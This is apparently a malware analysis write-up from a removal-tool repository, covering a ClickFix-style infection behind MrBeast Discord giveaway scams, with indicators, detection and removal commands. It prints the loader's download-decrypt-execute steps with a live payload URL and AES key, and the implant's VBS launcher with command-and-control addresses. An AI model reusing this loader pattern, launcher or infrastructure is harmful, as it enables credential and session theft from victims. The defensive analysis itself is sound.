# MrBeast Discord Scam: Fake Cloudflare → PowerShell Loader → AdobeARM Implant

A single-host analysis of the malware behind the MrBeast Discord giveaway scam, and of the ClickFix-style chain that delivers it.

Date of infection: **2026-12-13**. Analysis: static only, no execution of the sample.

The removal tool in this repository automates the checks and the cleanup described below: [README](../README.md). What it detects, and what it misses, is documented in [MRBEAST-DISCORD-SCAM-VARIANTS.md](MRBEAST-DISCORD-SCAM-VARIANTS.md).

---

## Summary

A fake Cloudflare "verify you are human" page asked for Win+R and a paste. The pasted command downloaded a 581 KB obfuscated PowerShell script, which displayed a second fake Cloudflare window and then fetched AES-256 encrypted shellcode from a remote host, decrypting and running it in memory.

One minute later the payload wrote a 5.9 MB unsigned executable to disk, disguised as Adobe ARM, and created persistence through the user's Startup folder: a shortcut to `wscript.exe`, a VBS launcher, and a copy of the executable under `%APPDATA%\Adobe\ARM`.

The implant executed twice, ten hours apart. The second run happened at logon, which is the part that turns a single mistake into an incident.

No registry Run key, scheduled task or service was used. That is why a standard autorun review returns clean on an infected machine.

---

## Timeline

All times local, 2026-12-13.

| Time | Event | Evidence |
|---|---|---|
| 11:41:22 | `curl.exe` downloads `S836.ps1` | Prefetch `CURL.EXE-*.pf`, file timestamps |
| 11:41:22 | `curandle.txt` written with the launch command | file content |
| 11:42:26 | Stage-2 executable dropped in `%TEMP%` | file timestamp |
| 11:42:35 | Copy in `%APPDATA%\Adobe\ARM`, VBS and Startup shortcut created | timestamps |
| 11:42:36 | Stage-2 executable executed | Prefetch `PP3MLUDAPC...EX-*.pf` |
| 22:09:23 | Executed again at logon through `wscript.exe` | BAM registry |

The gap matters. Between the two executions the machine was rebooted at least once, and the persistence survived it.

---

## Stage 1: the PowerShell loader

```text
Path    : %TEMP%\S836.ps1
Size    : 581,335 bytes
SHA-256 : BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12
```

The file is obfuscated with a word dictionary: 20 English words, two words per byte, combined arithmetically to rebuild the original bytes. The result reads like prose and contains about 25 KB of real script.

Execution is in memory. The decoded text is turned into a script block with `ScriptBlock::Create` and invoked through a delegate, so the second stage never appears as a file.

### What the decoded script does

It builds a WPF window titled `CloudTrust Auth`, styled like Cloudflare, with a progress bar and a **Verify** button. The victim is asked to verify themselves a second time, which is a neat piece of design: the first verification was the command paste, the second is a button click that starts the actual download.

On click:

```text
1. WebClient.DownloadData("http://85.234.100.31/yrjrs/sjrhsd.bba")
2. first 16 bytes of the response = AES-CBC IV
3. remainder decrypted with AES-256-CBC
4. key (base64): z+KwpDfalNDSM7Hxo8QS0DVUL1mJrMHVk8ViLqR/rOA=
5. VirtualAlloc with RWX protection, copy shellcode, CreateThread
6. console hidden via GetConsoleWindow → GetAncestor → ShowWindow(SW_HIDE)
7. while($true){ Start-Sleep -Seconds 30 } to keep the process alive
```

The P/Invoke class is named `TR1991`. The same class name, window title, URI pattern, size range and encoding scheme appear in public reporting on the ClickFix loader referred to as **Operation CloudFix**. Loader filenames follow `%TEMP%\[A-Z]\d{3}.ps1`; reported examples include `Z696.ps1` and `Z797.ps1`, this one was `S836.ps1`.

### Cleanup consequence

The `.bba` payload never touches the filesystem. There is no file to delete for this stage, no path to check, and nothing for a file-based scanner to quarantine. It lives in the memory of the process that loaded it and disappears when that process ends.

---

## Stage 2: the payload

```text
Path    : %TEMP%\PP3mLuDaPc1Twq0meZs0FZ7RTP.exe
Size    : 5,938,176 bytes
SHA-256 : 732CB4ED71E84810C4EFFC9AD84734B67AF0D590E217EDE06C710E7B79200F46
```

Native x64, unsigned, compile timestamp `2026-12-12 20:13:48 UTC`.

### Metadata

The version resource is fabricated:

| Field | Value |
|---|---|
| FileDescription | Resource Hacker Setup |
| CompanyName | Google LLC |
| ProductName | Resource Hacker Setup |
| OriginalFilename | `cleanmgr.exe` |
| InternalName | `cleanmgr` |

Enough to survive a casual look in Task Manager, not enough to survive `Get-AuthenticodeSignature`.

### Imports

Only `kernel32`, `user32`, `ole32`, `shlwapi` and `shell32`. No `ws2_32`, no `wininet`, no `winhttp`, despite the binary being clearly network-capable. The network functions are resolved at runtime, which keeps the static import table unremarkable and defeats simple API-based detection.

### Resources

The resource directory is ordinary: icons, string tables, an icon group, version information, a manifest. The exception is one `RCDATA` entry of exactly 3,145,728 bytes.

That entry begins with:

```text
; Application resource data
; generated for ui

<layout>
  <window width="385" height="1068" visible="false" />
```

followed by structured-looking numbers and random binary data. It has no function. Its only purpose is to inflate the binary and waste the time of anyone opening it expecting an embedded payload.

### Strings

```text
Connection established to %s:%d
Socket is connected
Connection reset by peer
```

A socket client. An implant or RAT, not a miner and not ransomware.

---

## Persistence

Created in the same minute as the drop.

### Copy

`%APPDATA%\Adobe\ARM\AdobeARM.exe` is byte-identical to the file in `%TEMP%`. Same size, same SHA-256.

### Launcher

`%APPDATA%\Adobe\ARM\AdobeARM.vbs`, 268 bytes:

```vbscript
Set ju = CreateObject("Wscript."+"Shell")
ju.CurrentDirectory = "C:\Users\<user>\AppData\Roaming\Adobe\ARM"
ju.Exec """C:\Users\<user>\AppData\Roaming\Adobe\ARM\AdobeARM.exe 68.164.4.84 123 81.127.234.248:d851bbe88dacb9e1aac1e956dde457d5 21101 XMZaapKW HuJnn4Je"
```

The `"Wscript."+"Shell"` concatenation is a trivial attempt to avoid string matching. It costs nothing and defeats rules that look for the literal.

The command line carries two endpoints and several identifiers:

```text
68.164.4.84                       port 123
81.127.234.248:<32 hex chars>     port 21101
XMZaapKW  HuJnn4Je                two 8-character strings
```

Without execution I can describe the structure but not assign a certain role to each field. It is consistent with a primary and a fallback endpoint, a campaign or key identifier, and two short instance identifiers. Anyone who has run this family in a lab will recognise the format better than I can.

### Startup shortcut

`%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\AdobeARM.lnk`

- Target: `C:\Windows\System32\wscript.exe`
- Arguments: the VBS path
- Icon: `imageres.dll,81`
- Description: `AdobeARM`

### The chain

```text
Startup folder → wscript.exe → AdobeARM.vbs → AdobeARM.exe <C2 arguments>
```

There is no Run key, no RunOnce entry, no scheduled task, no service and no WMI subscription. This is why a standard autorun review returns clean.

A check that requires no tools: legitimate Adobe ARM is installed under `Program Files`. A copy at `%APPDATA%\Adobe\ARM\AdobeARM.exe` is not legitimate, regardless of what the version tab says.

---

## Why this is the MrBeast / Discord scam

This chain is one of the mechanisms behind the "MrBeast $2,500 giveaway" and "free crypto casino credits" messages circulating on Discord.

1. The fake verification page causes the victim to run the loader.
2. The implant collects Discord tokens, browser cookies and saved passwords, Steam sessions and wallet data. Session cookies are the priority, because a valid cookie bypasses 2FA.
3. The attacker reuses the existing session. No password change and no MFA prompt occurs, because from the service's perspective the session is legitimate.
4. The compromised account sends the same lure to the victim's contacts, from an account they recognise.
5. The cycle repeats.

The messages look credible because they are not sent by impersonators. They are sent from real infected machines using real sessions.

The same infrastructure supports the "free Nitro", "vote for my team" and "check this clip" variants. The lure changes; the page and the token theft do not.

---

## Indicators of compromise

### Files

```text
%TEMP%\S836.ps1
%TEMP%\PP3mLuDaPc1Twq0meZs0FZ7RTP.exe
%TEMP%\curandle.txt
%APPDATA%\Adobe\ARM\AdobeARM.exe
%APPDATA%\Adobe\ARM\AdobeARM.vbs
%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\AdobeARM.lnk
```

### Hashes

```text
BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12  S836.ps1
732CB4ED71E84810C4EFFC9AD84734B67AF0D590E217EDE06C710E7B79200F46  stage 2 / AdobeARM.exe
17EE0D0015B14D44F2220E7C47F1198DF199F4A40C3CB62B9CE4803221505AB7  AdobeARM.vbs
98750C970207C7E1AB191DB617A13CEF6FE6685B94F241BDC20108F3B78280F6  Startup shortcut
```

### Network

```text
http://85.234.100.31/yrjrs/sjrhsd.bba
68.164.4.84:123
81.127.234.248:21101
```

`81.127.234.248` belongs to Telecom Italia and is more likely a compromised residential host than actor infrastructure. `68.164.4.84` is US hosting (Megapath).

### Configuration

```text
AES-256-CBC key (base64): z+KwpDfalNDSM7Hxo8QS0DVUL1mJrMHVk8ViLqR/rOA=
C2 argument, MD5-shaped : d851bbe88dacb9e1aac1e956dde457d5
Two 8-character strings : XMZaapKW, HuJnn4Je
```

### Host artefacts

```text
Window title          : CloudTrust Auth
P/Invoke class        : TR1991
Loader name pattern   : %TEMP%\[A-Z]\d{3}.ps1
Launcher file         : %TEMP%\curandle.txt
```

### Execution traces

```text
Prefetch : PP3MLUDAPC1TWQ0MEZS0FZ7RTP.EX-*.pf, CURL.EXE-*.pf
BAM      : wscript.exe entry at 22:09:23
```

One additional file in `%TEMP%` named `tic.txt`, 774 bytes, binary in content, could not be attributed to this chain with confidence.

---

## Detection

The commands below are read-only.

```powershell
# Large or obfuscated PowerShell in Temp
Get-ChildItem $env:TEMP -Filter *.ps1 -ErrorAction SilentlyContinue |
  Where-Object Length -gt 300KB |
  Select-Object FullName, Length, LastWriteTime

# The launcher file written by this kit
Test-Path "$env:TEMP\curandle.txt"

# The fake Adobe ARM directory
Get-ChildItem "$env:APPDATA\Adobe\ARM" -Force -ErrorAction SilentlyContinue

# Startup folder
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup" -Force

# Scheduled tasks worth reviewing
Get-ScheduledTask | Where-Object {
  ($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -match 'wscript|\.vbs|AdobeARM|AppData'
} | Select-Object TaskName, TaskPath

# WMI persistence
Get-CimInstance -Namespace root\subscription -Class __EventFilter
Get-CimInstance -Namespace root\subscription -Class CommandLineEventConsumer
Get-CimInstance -Namespace root\subscription -Class __FilterToConsumerBinding
```

Or run the tool in this repository:

```powershell
.\src\MrBeast-Discord-Scam-Remover.ps1
```

---

## Removal

The repository tool runs this sequence with backups and a manifest. The manual version is below, for reference and for machines where you cannot run a script.

Order: terminate, quarantine, verify, delete, reboot, verify again.

```powershell
# 1. Terminate running instances
Get-Process wscript,AdobeARM -ErrorAction SilentlyContinue | Stop-Process -Force

# 2. Quarantine (move, do not delete yet)
$q = "$env:USERPROFILE\Desktop\malware_quarantine"
New-Item -ItemType Directory -Force -Path $q | Out-Null
Move-Item "$env:TEMP\S836.ps1" $q -Force -ErrorAction SilentlyContinue
Move-Item "$env:TEMP\PP3mLuDaPc1Twq0meZs0FZ7RTP.exe" $q -Force -ErrorAction SilentlyContinue
Move-Item "$env:TEMP\curandle.txt" $q -Force -ErrorAction SilentlyContinue
Move-Item "$env:APPDATA\Adobe\ARM\AdobeARM.exe" $q -Force -ErrorAction SilentlyContinue
Move-Item "$env:APPDATA\Adobe\ARM\AdobeARM.vbs" $q -Force -ErrorAction SilentlyContinue
Move-Item "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\AdobeARM.lnk" $q -Force -ErrorAction SilentlyContinue

# 3. Delete after recording the hashes
Remove-Item "$env:APPDATA\Adobe\ARM" -Recurse -Force -ErrorAction SilentlyContinue

# 4. Verify
Get-Process wscript,AdobeARM -ErrorAction SilentlyContinue
Get-NetTCPConnection -ErrorAction SilentlyContinue |
  Where-Object { $_.RemoteAddress -in @("68.164.4.84","81.127.234.248","85.234.100.31") }

# 5. Reboot, then repeat the checks
```

When to reinstall rather than clean: unexplained persistence, autoruns you cannot account for, or a payload that executed more than once. In this case the implant ran twice with full user rights. At that point a reinstall is the only defensible option. Back up documents, not executables.

---

## Credential rotation

Assume exposure of: browser passwords and cookies, the Discord token, Steam session, wallet extensions and `wallet.dat`, SSH keys, VPN profiles and cloud CLI tokens.

Perform from a different device, in this order.

1. **Email.** It is the reset path for everything else.
2. **Discord.** Password, 2FA, then Settings → Devices → Remove all. Review sent messages and notify contacts.
3. **Steam, banking, exchanges, VPN.** Password and session revocation.
4. **Crypto.** If a wallet extension was present, treat the seed as compromised. New wallet on a clean device, transfer funds, revoke approvals.
5. **Any other authenticated service.** Log out all sessions.

A password change does not terminate an existing session. Revocation is the step that matters.

---

## Assessment and limitations

**Verified on the host:** files, sizes, hashes, paths, timestamps, registry entries and network destinations.

**Inference:** the relationship to the CloudFix loader is based on structural similarity, not on a shared sample. The final payload has no public attribution that I could find, and its hash has no public match.

**Not established:** what was exfiltrated, or whether additional modules were delivered after the first execution. Both sessions were long enough to allow it. Static inspection describes capabilities, not actions.

**Also not established:** whether the page that served this infection is still live. It was not revisited.

---

## References

- Public reporting on the ClickFix technique and the "Operation CloudFix" loader family.
- Microsoft Security Blog, *Think before you ClickFix*.
- Malwarebytes, reporting on fake verification pages used to deliver multiple malware families.

---

Maintained by [Pace1337](https://github.com/Pace1337). Samples and corrections are welcome through the issue tracker; do not attach live malware.
